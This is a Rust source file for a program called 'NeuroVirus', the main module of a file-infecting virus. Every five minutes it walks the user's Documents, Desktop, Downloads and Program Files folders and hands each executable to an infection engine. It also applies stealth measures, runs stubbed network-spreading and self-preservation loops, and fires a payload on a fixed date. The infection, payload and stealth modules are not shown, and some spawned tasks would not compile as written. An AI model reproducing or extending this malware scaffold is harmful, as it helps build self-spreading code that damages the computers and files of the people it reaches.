use std::sync::Arc;
use tokio::sync::Mutex;
use windows::Win32::Foundation::*;
use std::collections::HashSet;
use std::fs;
use std::path::{Path, PathBuf};
use chrono::{DateTime, Utc};
use walkdir::WalkDir;

mod infection;
mod payload;
mod stealth;

use infection::InfectionEngine;
use payload::PayloadExecutor;
use stealth::VirusStealth;

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct InfectionRecord {
    pub infected_file: String,
    pub infection_time: DateTime<Utc>,
    pub infection_type: String,
    pub payload_triggered: bool,
}

pub struct NeuroVirus {
    infection_engine: Arc<Mutex<InfectionEngine>>,
    payload_executor: Arc<Mutex<PayloadExecutor>>,
    stealth: VirusStealth,
    infected_files: Arc<Mutex<HashSet<String>>>,
    infection_records: Arc<Mutex<Vec<InfectionRecord>>>,
}

impl NeuroVirus {
    pub fn new() -> Self {
        Self {
            infection_engine: Arc::new(Mutex::new(InfectionEngine::new())),
            payload_executor: Arc::new(Mutex::new(PayloadExecutor::new())),
            stealth: VirusStealth::new(),
            infected_files: Arc::new(Mutex::new(HashSet::new())),
            infection_records: Arc::new(Mutex::new(Vec::new())),
        }
    }

    pub async fn initialize(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        println!("🦠 Initializing NeuroVirus...");

        // Apply stealth mechanisms
        self.stealth.apply_stealth()?;

        // Initialize infection engine
        {
            let mut engine = self.infection_engine.lock().await;
            engine.load_models()?;
        }

        // Initialize payload executor
        {
            let mut executor = self.payload_executor.lock().await;
            executor.initialize()?;
        }

        // Load existing infection records
        self.load_infection_records()?;

        println!("✅ NeuroVirus initialized successfully");
        Ok(())
    }

    pub async fn start_infection_cycle(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("🔄 Starting infection cycle...");

        // Start background infection tasks
        self.start_infection_tasks().await;

        // Start payload execution monitoring
        self.start_payload_monitoring().await;

        Ok(())
    }

    async fn start_infection_tasks(&self) {
        let infection_engine = Arc::clone(&self.infection_engine);
        let infected_files = Arc::clone(&self.infected_files);
        let infection_records = Arc::clone(&self.infection_records);

        // File scanning and infection task
        tokio::spawn(async move {
            Self::scan_and_infect_files(infection_engine, infected_files, infection_records).await;
        });

        // Network spreading task
        tokio::spawn(async move {
            Self::network_spreading().await;
        });

        // Self-preservation task
        tokio::spawn(async move {
            Self::self_preservation().await;
        });
    }

    async fn scan_and_infect_files(
        infection_engine: Arc<Mutex<InfectionEngine>>,
        infected_files: Arc<Mutex<HashSet<String>>>,
        infection_records: Arc<Mutex<Vec<InfectionRecord>>>,
    ) {
        loop {
            tokio::time::sleep(tokio::time::Duration::from_secs(300)).await; // Every 5 minutes

            // Scan common infection targets
            let targets = vec![
                Self::get_user_documents_dir(),
                Self::get_desktop_dir(),
                Self::get_downloads_dir(),
                Self::get_program_files_dir(),
            ];

            for target_dir in targets {
                if let Ok(dir) = target_dir {
                    Self::scan_directory(&dir, infection_engine.clone(), infected_files.clone(), infection_records.clone()).await;
                }
            }
        }
    }

    async fn scan_directory(
        dir: &Path,
        infection_engine: Arc<Mutex<InfectionEngine>>,
        infected_files: Arc<Mutex<HashSet<String>>>,
        infection_records: Arc<Mutex<Vec<InfectionRecord>>>,
    ) {
        if !dir.exists() {
            return;
        }

        for entry in WalkDir::new(dir).into_iter().filter_map(|e| e.ok()) {
            let path = entry.path();

            // Check if it's an executable file
            if Self::is_executable_file(path) {
                let path_str = path.to_string_lossy().to_string();

                // Check if already infected
                {
                    let infected = infected_files.lock().await;
                    if infected.contains(&path_str) {
                        continue;
                    }
                }

                // Attempt infection
                {
                    let mut engine = infection_engine.lock().await;
                    match engine.infect_file(path).await {
                        Ok(infection_type) => {
                            println!("✅ Infected: {}", path_str);

                            // Record infection
                            let record = InfectionRecord {
                                infected_file: path_str.clone(),
                                infection_time: Utc::now(),
                                infection_type,
                                payload_triggered: false,
                            };

                            {
                                let mut infected = infected_files.lock().await;
                                infected.insert(path_str);

                                let mut records = infection_records.lock().await;
                                records.push(record);
                            }
                        }
                        Err(e) => {
                            eprintln!("❌ Failed to infect {}: {}", path_str, e);
                        }
                    }
                }
            }
        }
    }

    async fn network_spreading(&self) {
        loop {
            tokio::time::sleep(tokio::time::Duration::from_secs(3600)).await; // Every hour

            // Attempt to spread via network shares, email, etc.
            // This is a placeholder for network spreading logic
            println!("🌐 Attempting network spreading...");
        }
    }

    async fn self_preservation(&self) {
        loop {
            tokio::time::sleep(tokio::time::Duration::from_secs(1800)).await; // Every 30 minutes

            // Ensure virus persistence and repair any damage to itself
            println!("🛡️ Self-preservation check...");
        }
    }

    async fn start_payload_monitoring(&self) {
        let payload_executor = Arc::clone(&self.payload_executor);
        let infection_records = Arc::clone(&self.infection_records);

        tokio::spawn(async move {
            Self::monitor_payload_triggers(payload_executor, infection_records).await;
        });
    }

    async fn monitor_payload_triggers(
        payload_executor: Arc<Mutex<PayloadExecutor>>,
        infection_records: Arc<Mutex<Vec<InfectionRecord>>>,
    ) {
        loop {
            tokio::time::sleep(tokio::time::Duration::from_secs(600)).await; // Every 10 minutes

            // Check for payload trigger conditions
            let should_trigger = Self::check_payload_conditions();

            if should_trigger {
                {
                    let mut executor = payload_executor.lock().await;
                    match executor.execute_payload().await {
                        Ok(_) => {
                            println!("💥 Payload executed successfully");

                            // Mark records as triggered
                            let mut records = infection_records.lock().await;
                            for record in records.iter_mut() {
                                if !record.payload_triggered {
                                    record.payload_triggered = true;
                                }
                            }
                        }
                        Err(e) => {
                            eprintln!("❌ Payload execution failed: {}", e);
                        }
                    }
                }
            }
        }
    }

    fn check_payload_conditions() -> bool {
        // Check various conditions for payload activation
        // This could be based on date, infection count, system conditions, etc.

        // Simple time-based trigger (example)
        let now = Utc::now();
        let trigger_date = chrono::NaiveDate::from_ymd_opt(2025, 12, 25).unwrap();
        let trigger_datetime = trigger_date.and_hms_opt(0, 0, 0).unwrap();

        now.date_naive() >= trigger_date
    }

    fn is_executable_file(path: &Path) -> bool {
        if let Some(extension) = path.extension() {
            let ext = extension.to_string_lossy().to_lowercase();
            matches!(ext.as_str(), "exe" | "dll" | "scr" | "pif" | "com" | "bat" | "cmd")
        } else {
            false
        }
    }

    fn get_user_documents_dir() -> Result<PathBuf, Box<dyn std::error::Error>> {
        Ok(dirs::document_dir().ok_or("No documents directory")?)
    }

    fn get_desktop_dir() -> Result<PathBuf, Box<dyn std::error::Error>> {
        Ok(dirs::desktop_dir().ok_or("No desktop directory")?)
    }

    fn get_downloads_dir() -> Result<PathBuf, Box<dyn std::error::Error>> {
        Ok(dirs::download_dir().ok_or("No downloads directory")?)
    }

    fn get_program_files_dir() -> Result<PathBuf, Box<dyn std::error::Error>> {
        Ok(PathBuf::from("C:\\Program Files"))
    }

    fn load_infection_records(&self) -> Result<(), Box<dyn std::error::Error>> {
        let records_file = "virus_infection_records.json";

        if Path::new(records_file).exists() {
            let data = fs::read_to_string(records_file)?;
            let records: Vec<InfectionRecord> = serde_json::from_str(&data)?;

            let mut infected = self.infected_files.blocking_lock();
            let mut records_store = self.infection_records.blocking_lock();

            for record in records {
                infected.insert(record.infected_file.clone());
                records_store.push(record);
            }
        }

        Ok(())
    }

    pub async fn save_state(&self) -> Result<(), Box<dyn std::error::Error>> {
        let records = self.infection_records.lock().await;
        let json = serde_json::to_string_pretty(&*records)?;
        fs::write("virus_infection_records.json", json)?;
        println!("💾 Virus state saved");
        Ok(())
    }

    pub async fn shutdown(&self) -> Result<(), Box<dyn std::error::Error>> {
        self.save_state().await?;
        println!("🛑 NeuroVirus shutdown complete");
        Ok(())
    }

    pub fn get_infection_stats(&self) -> (usize, usize) {
        let records = self.infection_records.blocking_lock();
        let total_infections = records.len();
        let triggered_payloads = records.iter().filter(|r| r.payload_triggered).count();
        (total_infections, triggered_payloads)
    }
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    let mut virus = NeuroVirus::new();
    virus.initialize().await?;
    virus.start_infection_cycle().await?;

    println!("🦠 NeuroVirus is active... Press Ctrl+C to stop");

    // Keep running
    tokio::signal::ctrl_c().await?;
    virus.shutdown().await?;

    Ok(())
}